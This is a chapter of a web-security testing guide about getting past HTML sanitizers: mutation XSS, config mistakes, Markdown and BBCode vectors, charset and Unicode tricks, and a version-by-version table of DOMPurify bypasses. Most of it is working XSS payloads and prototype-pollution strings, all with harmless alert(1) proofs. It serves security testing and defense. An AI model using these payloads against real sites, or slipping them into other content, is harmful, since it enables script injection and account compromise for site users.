# 05 · Sanitizers, mutation XSS, parser differentials, charset & Unicode

## Identify the sanitizer
- Client side: look for DOMPurify (`DOMPurify.sanitize`, `purify.min.js`, version string
  `DOMPurify.version`), sanitize-html, js-xss (`filterXSS`), Google Closure, the Angular
  built-in sanitizer, Trusted Types policies, and the browser Sanitizer API (`setHTML`).
- Server side: Bleach (Python, deprecated), HTML Purifier (PHP), OWASP Java HTML Sanitizer,
  Loofah/Rails `sanitize`, Ruby Sanitize, .NET HtmlSanitizer, Go bluemonday.
- **Old version = known bypasses.** Get the exact version and look up the advisories
  (GitHub security advisories, Snyk). DOMPurify had mXSS/namespace bypasses in 2.0.x,
  around 2.2.x, and 3.1.x (e.g. 2024 nesting-depth mXSS issues, fixed in 3.1.3 and later). Bleach
  and sanitize-html have their own advisories.

## Mutation XSS (mXSS) — sanitizer and browser disagree
The sanitizer parses → serializes → the browser re-parses the string → the DOM differs
from what was checked. Classic shapes (try them against old or misconfigured sanitizers):
- Namespace confusion (SVG/MathML vs HTML):
  `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>`
  (bypassed DOMPurify ≤2.0.16).
- `<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">` (DOMPurify 2.0.0 era).
- `<math><mi><style><img src=x onerror=alert(1)></style></mi></math>` (style contents are
  raw text in HTML but markup in MathML).
- `<noscript><p title="</noscript><img src=x onerror=alert(1)>">`. The sanitizer parses
  with scripting off, the browser with scripting on.
- Comments and CDATA in foreign content: `<svg><![CDATA[><img src=x onerror=alert(1)>]]>`.
- `<template>`, `<select>`, `<table>` foster-parenting quirks: markup moved out of tables.
- **Double sanitize/serialize pipelines** (sanitize → store → edit → re-save) and
  **post-sanitize modification** (the app runs `.replace()` or templating on sanitized
  HTML, e.g. replacing `:emoji:` or `@mention` → re-opens quotes or tags). Look for string
  operations applied after sanitizing; this is the most common real-world mXSS today.
- Sanitize in one place, render in another context. Sanitized for an HTML body, then put
  into an attribute or `srcdoc`, or decoded once more (`&lt;` → `<`).

## Config holes (even with an up-to-date sanitizer)
- Allowed `style` → CSS injection; allowed `id/name` → DOM clobbering (chapter 03);
  allowed `<a href>` without protocol filtering → `javascript:`; allowed `data-*` attributes
  + a framework that reads them (script gadgets, chapter 04); `ALLOW_UNKNOWN_PROTOCOLS`,
  `ADD_TAGS: ['iframe']`, custom hooks; `<form>` + `formaction` allowed; SVG allowed
  (`<svg><a><animate attributeName=href values=javascript:alert(1) /><text>click</text></a>`);
  `<use href=data:...>` (old browsers).

## Markdown / WYSIWYG / BBCode
- Markdown links and images: `[x](javascript:alert(1))`, `[x](JaVaScRiPt:alert(1))`,
  `[x](javascript&#58;alert(1))`, `[x](<javascript:alert(1)>)`, reference-style
  `[x][1]` + `[1]: javascript:alert(1)`, `![x](https://a"onerror="alert(1))` (renderers that
  don't escape quotes), autolinks `<javascript:alert(1)>`.
- Raw HTML pass-through (many renderers allow it by default), `<details>`/`<summary>`,
  HTML inside tables, and footnotes.
- Renderer differential: the preview uses a client-side renderer, the saved view a
  server-side one (or the reverse). Test both. Mobile apps often render a third way.
- WYSIWYG editors (TinyMCE, CKEditor, Quill, Froala, Summernote): the client sanitizes, but
  the API accepts raw HTML. Replay the save request in Caido with the payload in the
  stored HTML field. Check the editor version for CVEs.
- BBCode/wiki markup: `[url=javascript:alert(1)]`, `[img]x" onerror="alert(1)[/img]`, nested tags.

## Charset and encoding tricks
- **Missing charset** (no `charset` in Content-Type and no `<meta charset>`): the
  ISO-2022-JP auto-detection trick. Escape sequences (`ESC ( J`) switch the decoder so
  that `\` decodes as ¥, which breaks backslash escaping in JS strings. Also
  `ESC $ B` to swallow quotes (SonarSource research, 2024). Check for missing charset
  declarations on pages with JS-string reflections.
- UTF-7 is dead in modern browsers. Ignore it unless the target is a legacy embedded browser.
- **Unicode normalization server-side** (NFKC/NFKD): `＜` (U+FF1C) → `<`, `＂` → `"`,
  and `﹤`. A filter checks before normalizing, the output is normalized → bypass. Also
  case mapping: `ſ` → `S` and `ı` → `I` after upper/lower-casing.
- Overlong UTF-8 / invalid bytes dropped by the server (`%C0%BC` → `<` in buggy decoders),
  and null bytes (`<scr%00ipt>`) stripped after the filter.
- Double URL-decoding (`%253C`) when a proxy or framework decodes twice.
- HTML-entity decoding contexts: in attributes and event handlers entities are decoded
  (chapter 02), but in `<script>` they're not.

## DOMPurify bypass history — match the version, then the config
Get `DOMPurify.version` (or the bundled `purify` banner in `js/`) AND the config passed to
`sanitize()` (grep `sanitize(` in the bundle). Then check: is the output re-parsed in a DIFFERENT
context (wrapped in `<noscript>`/`<textarea>`/`<style>`/`<template>`, concatenated, run through a
markdown renderer, or set via `setHTMLUnsafe`)? That's where most real-world bypasses live.
| version / config | class | payload shape |
|---|---|---|
| < 2.0.17 | namespace confusion (math/mtext/mglyph/style) | `<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>` |
| < 2.2.2 | namespace confusion (svg p style) | `<svg><p><style><img src=x onerror=alert(1)></style></p></svg>` / `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>` |
| ≤ 2.2.3 | mXSS via option/mglyph | `<math><mtext><option><FAKEFAKE><option></option><mglyph><svg><mtext><style><a title="</style><img src onerror=alert(1)>">` |
| ≤ 2.0.12 | prototype pollution config | `?__proto__[ALLOWED_ATTR][0]=onerror&__proto__[ALLOWED_ATTR][1]=src` · `__proto__[documentMode]=9` |
| ≤ 3.1.0 | **node flattening** past the parser's nesting limit (~512) + `<caption>`/table insertion mode | ~506 nested `<div>` + `<table><caption><svg><title><table><caption></caption></table></title><style><a id="</style><img src=x onerror=alert()>"></a></style></svg></caption></table>` (not Firefox) |
| ≤ 3.1.1 | `__depth` clobbering: `<form><input name=parentNode>` resets the depth counter | nested divs + two `<form><input name="parentNode">` rounds + the caption/svg/desc/style payload |
| ≤ 3.1.2 | `<image>`→`<img>` rename inside SVG, `<a>` allowed in both namespaces; third-parse form/table reordering | nested form/svg/image/a/desc/style |
| < 3.1.3 / CVE-2024-45801 / CVE-2024-47875 | nesting-based mXSS | `<form><math><mtext><table><mglyph><style><img src=x onerror=alert(1)>` |
| ≤ 3.2.3, **SAFE_FOR_TEMPLATES + CUSTOM_ELEMENT_HANDLING** (CVE-2025-26791) | template-expression strip removes `</style>`; `<! ` bogus comment evades the regex | `<math><foo-test><mi><li><table><foo-test><li></li></foo-test><a><style><! ${</style>}<foo-b id="><img src onerror='alert(1)'>">x</foo-b></a></table></li></mi></foo-test></math>` |
| SAFE_FOR_TEMPLATES generally | split template expressions re-joined after removal → CSTI | `<div id=app>{<foo></foo>{constructor.constructor("alert(1)")()}<foo></foo>}</div>` |
| 3.0.1–3.3.3 (CVE-2026-41238, fixed 3.4.0) | custom-element config `\|\| {}` inherits from Object.prototype → with ANY prototype pollution | `Object.prototype.tagNameCheck=/.*/; Object.prototype.attributeNameCheck=/.*/` then `<x-x autofocus tabindex=0 onfocus=alert(1)>` |
| ≤ 3.3.1 (GHSA-h8r8-wccr-v5f2, fixed 3.3.2) | output re-parsed inside special wrappers | sanitized HTML later wrapped and assigned via innerHTML |
| CVE-2026-0540 (SAFE_FOR_XML rawtext list incomplete) | closing tag hidden in an attribute, activated when the app wraps output in that rawtext element | `<noscript><p title="</noscript><img src=x onerror=alert(1)>">` · same with `textarea`, `style`, `xmp`, `noembed`, `noframes`, `iframe`, `title` |
| 3.4.4 (CVE-2026-47423, fixed 3.4.5; Chrome customizable select) | `<selectedcontent>` re-clones option content after sanitize | `<select><button><selectedcontent></selectedcontent></button><option selected><img src=x onerror=alert(1)>x` |
| 3.4.x < 3.4.15 (Chrome declarative partial updates) | `<template for>`/`patchsrc` applied after sanitization | `<svg><?marker name="x"></svg><template for="x"><style><img src onerror=alert()></style></template>` |
| `IN_PLACE: true` with nodes from another realm / DOM input (fixed 3.4.12–3.4.15) | live-node quirks: `setAttributeNS(null,'ONERROR',…)` survives lowercase removal; text nodes `</style><img…>` inside style/xmp built via DOM | only if the app sanitizes DOM nodes, not strings |
| **config foot-guns (any version)** | `ADD_TAGS:['iframe']`/`script`, `ADD_ATTR:['on*']`, `ALLOW_UNKNOWN_PROTOCOLS`, `ADD_URI_SAFE_ATTR`, permissive `CUSTOM_ELEMENT_HANDLING` (`/.*/`), `ADD_TAGS` function overriding `FORBID_TAGS`, `WHOLE_DOCUMENT`, hooks that re-add attributes | read the config — often the easiest bypass |
| **integration foot-guns** | sanitize THEN modify (string replace, markdown, i18n interpolation, `.replace(/x/,'<b>')`), sanitize in jsdom on the server (noscript/clobbering parse differently than the browser), sanitize the HTML then insert it into an SVG/MathML context, or `DOMPurify.sanitize(x).toString()` passed to a template engine that decodes entities | check the code path, not just the version |
Sources: cure53/DOMPurify wiki "Attack Classes & Bypass History", mizu.re DOMPurify series,
Securitum (Bentkowski), ensy.zip. Same classes hit other sanitizers: sanitize-html, js-xss,
Bleach (deprecated), HtmlSanitizer (.NET), OWASP Java HTML Sanitizer, Loofah/Rails, jsoup
(`Safelist.relaxed()` + `preserveRelativeLinks`), bluemonday, ammonia — check their advisories.
Server-side parser differentials: the sanitizer's parser (html5lib/jsdom/parse5/lxml/jsoup)
vs the browser, e.g. `<svg><style>&lt;img src=x onerror=alert(1)&gt;<keygen>` (old jsdom),
`</div><math><style><!--</style><img src onerror=alert()>` (parse5-based).
